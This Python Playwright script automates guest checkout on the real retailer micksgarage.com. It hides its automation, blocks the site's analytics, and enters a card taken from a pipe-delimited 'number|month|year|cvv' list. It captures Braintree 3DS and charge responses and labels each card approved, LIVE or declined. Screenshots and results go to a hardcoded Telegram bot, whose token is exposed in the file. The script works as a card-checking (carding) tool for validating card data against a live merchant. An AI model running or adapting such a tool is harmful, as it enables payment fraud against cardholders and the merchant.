#!/usr/bin/env python3
# ============================================================
#  micks_test.py — v7 — Final
#  - confirm email + address fields
#  - terms checkbox
#  - Card click → Braintree Drop-in
# ============================================================

import os
import re
import json
import time
import asyncio
import httpx
from datetime import datetime

from playwright.async_api import async_playwright

MICKS_URL = "https://www.micksgarage.com"
BASKET_URL = "https://www.micksgarage.com/en-gb/basket"

SCREENSHOT_DIR = "screenshots"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = ["5332810000000022|12|2029|123"]

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro680@gmail.com",
    "confirm_email": "wafabro680@gmail.com",
    "phone": "2013887682",  # Ireland +353 — without +353
    "phone_full": "+3532013887682",
    "address1": "W23",
    "address2": "W34",
    "address3": "W35",
    "town": "Yfy",
    "county": "Carifnia",
    "postcode": "E56 S67",
    "country_code": "IM",
    "country_name": "Isle of Man",
}

BLOCK_DOMAINS = [
    "google-analytics.com", "googletagmanager.com", "doubleclick.net",
    "facebook.net", "facebook.com", "tiktok.com", "klaviyo.com",
    "clarity.ms", "bing.com", "bat.bing.com", "hotjar.com",
    "cloudflareinsights.com", "wonderpush.com", "cookie-script.com",
    "youtube.com", "ytimg.com", "googleadservices.com",
]

captured = {
    "payment_method_token": None,
    "nonce": None,
    "lookup_response": None,
    "charge_response": None,
    "redirect_url": None,
}


def log(msg):
    print(f"[MICKS] {msg}", flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"shot → {name}")
        await tg_send_photo(path, caption or name)
        return path
    except Exception as e:
        log(f"shot err: {e}")


INIT_SCRIPT = """
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'languages', {get: () => ['en-GB', 'en']});
Object.defineProperty(navigator, 'platform', {get: () => 'Win32'});

window.__micksCaptured = {
    requests: [],
    charge_response: null,
    lookup_response: null,
    nonce: null,
    payment_method_token: null,
};

const _record = (type, method, url, body, status, response) => {
    try {
        window.__micksCaptured.requests.push({
            ts: Date.now(), type, method, url: url.substring(0, 300),
            body: body ? String(body).substring(0, 3000) : null,
            status, response: response ? String(response).substring(0, 3000) : null,
        });
        if (url.includes('/three_d_secure/lookup') && response) {
            window.__micksCaptured.lookup_response = response;
            try {
                const j = JSON.parse(response);
                if (j.paymentMethod) window.__micksCaptured.nonce = j.paymentMethod.nonce;
            } catch(e){}
        }
        if (url.includes('guestbraintreepostpayment') && response) {
            window.__micksCaptured.charge_response = response;
            try {
                const j = JSON.parse(response);
                window.__micksCaptured.payment_method_token = j.PaymentMethodToken;
            } catch(e){}
        }
    } catch(e) {}
};

const _origFetch = window.fetch;
window.fetch = function(...args) {
    const url = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url) || '';
    const method = (args[1] && args[1].method) || 'GET';
    const body = (args[1] && args[1].body) || null;
    return _origFetch.apply(this, args).then(async res => {
        let text = '';
        const ct = res.headers.get('content-type') || '';
        if (ct.includes('json') || ct.includes('text')) {
            try { const clone = res.clone(); text = await clone.text(); } catch(e){}
        }
        _record('FETCH', method, url, body, res.status, text);
        return res;
    });
};
"""


async def main():
    await tg_send_text("🚀 Micks v7 — confirm email + address + terms")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
            ],
        )
        try:
            ctx = await browser.new_context(
                user_agent=(
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/139.0.0.0 Safari/537.36"
                ),
                viewport={"width": 1280, "height": 900},
                locale="en-GB",
                timezone_id="Europe/London",
                extra_http_headers={"Accept-Language": "en-GB,en;q=0.9"},
            )
            await ctx.add_init_script(INIT_SCRIPT)

            async def block_analytics(route):
                url = route.request.url
                for d in BLOCK_DOMAINS:
                    if d in url:
                        await route.abort()
                        return
                await route.continue_()

            await ctx.route("**/*", block_analytics)
            page = await ctx.new_page()

            # PYTHON HOOKS
            async def on_request(req):
                url = req.url
                try:
                    if "guestbraintreepostpayment" in url and req.method == "POST":
                        pd = req.post_data or ""
                        log(f"→ POST charge")
                        if pd:
                            try:
                                j = json.loads(pd)
                                captured["payment_method_token"] = j.get("PaymentMethodToken")
                            except Exception:
                                pass
                except Exception:
                    pass

            async def on_response(resp):
                url = resp.url
                try:
                    if "api.braintreegateway.com" in url and "/three_d_secure/lookup" in url:
                        txt = await resp.text()
                        log(f"← 3DS lookup: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["lookup_response"] = j
                            pm = j.get("paymentMethod", {})
                            captured["nonce"] = pm.get("nonce")
                            tds = pm.get("threeDSecureInfo", {})
                            log(f"  nonce: {captured['nonce']}")
                            log(f"  status: {tds.get('status')}")
                            await tg_send_text(
                                f"← 3DS ({resp.status})\n"
                                f"nonce: {captured['nonce']}\n"
                                f"status: {tds.get('status')}"
                            )
                        except Exception:
                            pass

                    if "guestbraintreepostpayment" in url:
                        txt = await resp.text()
                        log(f"← charge: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["charge_response"] = j
                            status = j.get("Status")
                            err = j.get("ErrorDetails", {})
                            ec = err.get("ErrorCode")
                            emsg = err.get("ErrorMessage")
                            log(f"  Status: {status} | ErrorCode: {ec} | Msg: {emsg}")
                            classified = classify_micks(status, ec, emsg)
                            log(f"  → {classified}")
                            await tg_send_text(
                                f"← charge\n"
                                f"Status: {status}\n"
                                f"ErrorCode: {ec}\n"
                                f"Message: {emsg}\n"
                                f"→ {classified}"
                            )
                        except Exception:
                            pass
                except Exception:
                    pass

            page.on("request", on_request)
            page.on("response", on_response)

            # STEP 1: OPEN
            log("opening micksgarage.com")
            await page.goto(MICKS_URL, wait_until="domcontentloaded", timeout=90000)
            try:
                await page.wait_for_load_state("networkidle", timeout=60000)
            except Exception:
                log("networkidle timeout")
            await page.wait_for_timeout(3000)

            # cookie
            try:
                for sel in ['button:has-text("ACCEPT ALL")', 'button:has-text("Accept All")', 'button:has-text("Accept")']:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        await page.wait_for_timeout(1000)
                        break
            except Exception:
                pass

            await shot(page, "01_home", "01 — Home")

            # STEP 2: SEARCH
            log("searching product")
            try:
                search = page.locator('input[type="search"], input[placeholder*="Search" i]').first
                if await search.count() > 0:
                    await search.wait_for(state="visible", timeout=30000)
                    await search.wait_for(state="editable", timeout=30000)
                    await search.click()
                    await search.fill("Gripster Skins Thick Orange Nitrile Gloves")
                    await search.press("Enter")
                    await page.wait_for_timeout(4000)
                    log("✓ search")
            except Exception as e:
                log(f"search err: {e}")

            try:
                product = page.locator('a:has-text("Gripster Skins Thick Orange Nitrile Gloves")').first
                if await product.count() > 0:
                    await product.click()
                    await page.wait_for_timeout(4000)
                    log("✓ product")
            except Exception as e:
                log(f"product err: {e}")

            try:
                add_btn = page.locator('button:has-text("Add")').first
                if await add_btn.count() > 0:
                    await add_btn.click()
                    await page.wait_for_timeout(3000)
                    log("✓ added")
            except Exception as e:
                log(f"add err: {e}")

            # STEP 3: BASKET → ISLE OF MAN
            log("going to basket")
            await page.goto(BASKET_URL, wait_until="domcontentloaded", timeout=90000)
            try:
                await page.wait_for_load_state("networkidle", timeout=30000)
            except Exception:
                pass
            await page.wait_for_timeout(3000)

            log("shipping → Isle of Man")
            try:
                change_btn = page.locator('a:has-text("Change Shipping Country"), button:has-text("Change Shipping Country")').first
                if await change_btn.count() > 0:
                    await change_btn.click()
                    await page.wait_for_timeout(2000)
                dropdowns = page.locator('select')
                count = await dropdowns.count()
                for i in range(count):
                    d = dropdowns.nth(i)
                    try:
                        options = await d.locator('option').all_inner_texts()
                        if any("Isle of Man" in o for o in options):
                            await d.select_option(label="Isle of Man")
                            await page.wait_for_timeout(2000)
                            log("✓ shipping = Isle of Man")
                            break
                    except Exception:
                        continue
                confirm = page.locator('button:has-text("Confirm"), button:has-text("Save"), button:has-text("Update")').first
                if await confirm.count() > 0:
                    await confirm.click()
                    await page.wait_for_timeout(2000)
            except Exception as e:
                log(f"shipping err: {e}")

            await shot(page, "02_basket", "02 — Basket")

            # STEP 4: CHECKOUT → GUEST
            log("clicking Checkout")
            try:
                checkout_btn = page.locator('button:has-text("Checkout"), a:has-text("Checkout")').first
                if await checkout_btn.count() > 0:
                    await checkout_btn.click()
            except Exception as e:
                log(f"checkout err: {e}")

            await page.wait_for_timeout(3000)
            await shot(page, "03_modal", "03 — Modal")

            log("clicking Guest Checkout")
            guest_clicked = False
            for sel in [
                'button:has-text("Guest Checkout")',
                'button:has-text("Guest checkout")',
                'button:has-text("GUEST CHECKOUT")',
                'a:has-text("Guest Checkout")',
            ]:
                try:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        log(f"✓ clicked: {sel}")
                        guest_clicked = True
                        break
                except Exception:
                    continue

            if not guest_clicked:
                try:
                    found = await page.evaluate("""() => {
                        const all = document.querySelectorAll('button, a, div[role="button"]');
                        for (const el of all) {
                            const t = (el.innerText || el.textContent || '').trim().toLowerCase();
                            if (t.includes('guest') && t.includes('checkout')) { el.click(); return true; }
                        }
                        return false;
                    }""")
                    if found:
                        log("✓ Guest (js)")
                        guest_clicked = True
                except Exception:
                    pass

            if not guest_clicked:
                log("❌ Guest Checkout not found")
                await tg_send_text("❌ Guest Checkout not found")
                return

            await page.wait_for_timeout(5000)
            await shot(page, "04_checkout", "04 — Checkout")

            # STEP 5: FILL — confirm email + address
            log("filling form")
            async def fill_field(selectors, value):
                for sel in selectors:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.wait_for_timeout(100)
                            await loc.fill(value)
                            await page.wait_for_timeout(100)
                            return True
                    except Exception:
                        continue
                return False

            # personal info
            await fill_field(['input[name="FirstName"]', 'input[placeholder*="First" i]'], CUSTOMER["first_name"])
            await fill_field(['input[name="LastName"]', 'input[placeholder*="Last" i]'], CUSTOMER["last_name"])
            await fill_field(['input[name="Email"]', 'input[type="email"]'], CUSTOMER["email"])
            await fill_field(['input[name="ConfirmEmail"]', 'input[placeholder*="Confirm" i]',
                              'input[name*="confirm" i]'], CUSTOMER["confirm_email"])
            await fill_field(['input[name="Phone"]', 'input[type="tel"]'], CUSTOMER["phone"])

            # address
            await fill_field(['input[name="Address1"]', 'input[placeholder*="Address line 1" i]',
                              'input[id*="address1" i]'], CUSTOMER["address1"])
            await fill_field(['input[name="Address2"]', 'input[placeholder*="Address line 2" i]',
                              'input[id*="address2" i]'], CUSTOMER["address2"])
            await fill_field(['input[name="Address3"]', 'input[placeholder*="Address line 3" i]',
                              'input[id*="address3" i]'], CUSTOMER["address3"])
            await fill_field(['input[name="Town"]', 'input[placeholder*="Town" i]'], CUSTOMER["town"])
            await fill_field(['input[name="County"]', 'input[placeholder*="County" i]'], CUSTOMER["county"])
            await fill_field(['input[name="PostCode"]', 'input[placeholder*="Post" i]'], CUSTOMER["postcode"])

            await page.wait_for_timeout(1500)
            await shot(page, "05_personal", "05 — Personal info + address")

            # STEP 6: SELECT CARD — click the Card button
            log("selecting Card payment method")
            card_selected = False
            for sel in [
                'button:has-text("Card")',
                'button:has-text("Pay with card")',
                'label:has-text("Card")',
                'div:has-text("Card")',
                'input[value="Card"]',
                '[class*="payment-method"]:has-text("Card")',
            ]:
                try:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        await page.wait_for_timeout(3000)
                        log(f"✓ Card selected: {sel}")
                        card_selected = True
                        break
                except Exception:
                    continue

            if not card_selected:
                # JS fallback
                try:
                    found = await page.evaluate("""() => {
                        const all = document.querySelectorAll('button, label, div[role="button"], div[class*="payment"]');
                        for (const el of all) {
                            const t = (el.innerText || el.textContent || '').trim();
                            if (t === 'Card' || t.includes('Pay with card')) {
                                el.click();
                                return true;
                            }
                        }
                        return false;
                    }""")
                    if found:
                        log("✓ Card selected (js)")
                        card_selected = True
                except Exception:
                    pass

            await page.wait_for_timeout(3000)
            await shot(page, "06_card_selected", "06 — Card selected")

            # STEP 7: BRAINTREE DROP-IN
            log("waiting for Braintree Drop-in")
            bt_frame = None
            for _ in range(40):
                for f in page.frames:
                    fu = f.url or ""
                    if "braintree" in fu or "payments.braintree-api.com" in fu:
                        bt_frame = f
                        log(f"✓ Braintree frame: {fu[:120]}")
                        break
                if bt_frame:
                    break
                await page.wait_for_timeout(500)

            if not bt_frame:
                log("no braintree iframe — looking for card input")
                for sel in ['input[name*="card" i]', 'input[placeholder*="Card" i]',
                            'input[placeholder*="Card Number" i]']:
                    try:
                        loc = page.locator(sel).first
                        if await loc.count() > 0:
                            bt_frame = page
                            log(f"✓ card input: {sel}")
                            break
                    except Exception:
                        continue

            await shot(page, "07_braintree", "07 — Braintree Drop-in")

            # STEP 8: FILL CARD
            if bt_frame:
                card_full = TEST_CARDS[0]
                parts = card_full.split("|")
                cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]
                log(f"filling card: {cc[:6]}****{cc[-4:]}")

                async def fill_card(selectors, value):
                    for sel in selectors:
                        try:
                            loc = bt_frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await page.wait_for_timeout(200)
                                await page.keyboard.press("Control+A")
                                await page.keyboard.press("Delete")
                                await page.keyboard.type(value, delay=80)
                                await page.keyboard.press("Tab")
                                await page.wait_for_timeout(300)
                                return True
                        except Exception:
                            continue
                    return False

                await fill_card(['input[name="credit-card-number"]', 'input[autocomplete="cc-number"]',
                                'input[name*="card" i]', '#credit-card-number',
                                'input[placeholder*="Card Number" i]'], cc)
                await fill_card(['input[name="expiration"]', 'input[name="expiration-date"]',
                                'input[autocomplete="cc-exp"]', '#expiration',
                                'input[placeholder*="MM" i]'], f"{mm}/{yy}")
                await fill_card(['input[name="cvv"]', 'input[name="cvc"]',
                                'input[autocomplete="cc-csc"]', '#cvv',
                                'input[placeholder*="CVV" i]', 'input[placeholder*="cvc" i]'], cvv)
                await page.wait_for_timeout(1000)
                await shot(page, "08_card", "08 — Card filled")

            # STEP 9: TERMS CHECKBOX — agree
            log("agreeing to terms")
            terms_checked = False
            try:
                # look for checkbox near "Terms" / "Conditions" / "By placing an order"
                checkboxes = page.locator('input[type="checkbox"]')
                cb_count = await checkboxes.count()
                log(f"  found {cb_count} checkboxes")
                for i in range(cb_count):
                    cb = checkboxes.nth(i)
                    try:
                        # get label text near checkbox
                        label_txt = await cb.evaluate("""(el) => {
                            let txt = '';
                            if (el.labels && el.labels.length) txt = el.labels[0].innerText;
                            if (!txt && el.parentElement) txt = el.parentElement.innerText;
                            if (!txt) txt = el.id + ' ' + el.name + ' ' + el.className;
                            return (txt || '').toLowerCase();
                        }""")
                        if any(k in label_txt for k in ['terms', 'condition', 'agree', 'accept', 'policy']):
                            is_checked = await cb.is_checked()
                            if not is_checked:
                                await cb.scroll_into_view_if_needed()
                                await cb.click(force=True)
                                await page.wait_for_timeout(500)
                            terms_checked = True
                            log(f"✓ terms checkbox checked (label: {label_txt[:60]})")
                            break
                    except Exception:
                        continue

                if not terms_checked:
                    # JS fallback — find checkbox with terms-related label
                    try:
                        result = await page.evaluate("""() => {
                            const cbs = document.querySelectorAll('input[type="checkbox"]');
                            for (const cb of cbs) {
                                let txt = '';
                                if (cb.labels && cb.labels.length) txt = cb.labels[0].innerText;
                                if (!txt && cb.parentElement) txt = cb.parentElement.innerText;
                                txt = (txt || '').toLowerCase();
                                if (txt.includes('terms') || txt.includes('condition') || txt.includes('agree') || txt.includes('accept')) {
                                    if (!cb.checked) cb.click();
                                    return txt.substring(0, 80);
                                }
                            }
                            return null;
                        }""")
                        if result:
                            terms_checked = True
                            log(f"✓ terms (js): {result}")
                    except Exception as e:
                        log(f"terms js err: {e}")
            except Exception as e:
                log(f"terms err: {e}")

            if not terms_checked:
                log("⚠ terms checkbox not found — trying to proceed anyway")

            await page.wait_for_timeout(1000)
            await shot(page, "09_terms", "09 — Terms checked")

            # STEP 10: PLACE ORDER
            log("clicking Place Order")
            try:
                for sel in [
                    'button:has-text("Place Order")',
                    'button:has-text("Place order")',
                    'button:has-text("Pay Now")',
                    'button:has-text("Pay now")',
                    'button:has-text("Complete Order")',
                    'button:has-text("Buy Now")',
                    'button[type="submit"]',
                ]:
                    pay_btn = page.locator(sel).first
                    if await pay_btn.count() > 0:
                        await pay_btn.click()
                        log(f"✓ clicked: {sel}")
                        break
            except Exception as e:
                log(f"pay err: {e}")

            # STEP 11: POLL — 60s
            log("polling for charge (60s max)...")
            await tg_send_text("⏳ polling for charge...")
            for i in range(12):
                await page.wait_for_timeout(5000)
                try:
                    page_data = await page.evaluate("() => window.__micksCaptured || null")
                    if page_data:
                        if page_data.get("charge_response"):
                            log(f"✓ charge captured at {(i+1)*5}s")
                            cr = page_data["charge_response"]
                            captured["charge_response"] = json.loads(cr) if isinstance(cr, str) else cr
                        if page_data.get("lookup_response") and not captured["lookup_response"]:
                            lr = page_data["lookup_response"]
                            captured["lookup_response"] = json.loads(lr) if isinstance(lr, str) else lr
                        if page_data.get("nonce") and not captured["nonce"]:
                            captured["nonce"] = page_data["nonce"]
                        if page_data.get("payment_method_token") and not captured["payment_method_token"]:
                            captured["payment_method_token"] = page_data["payment_method_token"]
                        if captured["charge_response"]:
                            break
                except Exception:
                    pass

            await shot(page, "10_final", "10 — Final")

            charge = captured["charge_response"] if isinstance(captured["charge_response"], dict) else {}
            summary = {
                "payment_method_token": captured["payment_method_token"],
                "nonce": captured["nonce"],
                "charge_status": charge.get("Status"),
                "charge_error_code": charge.get("ErrorDetails", {}).get("ErrorCode") if charge else None,
                "charge_error_message": charge.get("ErrorDetails", {}).get("ErrorMessage") if charge else None,
                "transaction_id": charge.get("TransactionID") if charge else None,
                "order_id": charge.get("OrderID") if charge else None,
                "url": page.url[:200],
            }
            log(f"FINAL: {json.dumps(summary, indent=2)}")
            await tg_send_text(f"=== FINAL ===\n{json.dumps(summary, indent=2)}")

            if charge:
                classified = classify_micks(charge.get("Status"), charge.get("ErrorDetails", {}).get("ErrorCode"), charge.get("ErrorDetails", {}).get("ErrorMessage"))
                await tg_send_text(f"🎯 RESULT: {classified}")

            await tg_send_text("✅ Done")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


def classify_micks(status, error_code, error_msg):
    msg = (error_msg or "").lower()
    ec = error_code or 0
    if status == 1:
        return "CHARGE — approved"
    if ec == 0 and "three_d_secure" in msg:
        return "DECLINED — 3DS Failed"
    if ec == 1011 or "fraudulent" in msg:
        return "DECLINED — Fraud Rejected"
    if ec == 2044 or "call issuer" in msg:
        return "DECLINED — Call Issuer"
    if "insufficient" in msg:
        return "LIVE — Insufficient Funds"
    if status == 2:
        return f"DECLINED — {error_msg or 'Declined'}"
    return f"ERROR — {error_msg or f'Status {status}'}"


if __name__ == "__main__":
    asyncio.run(main())
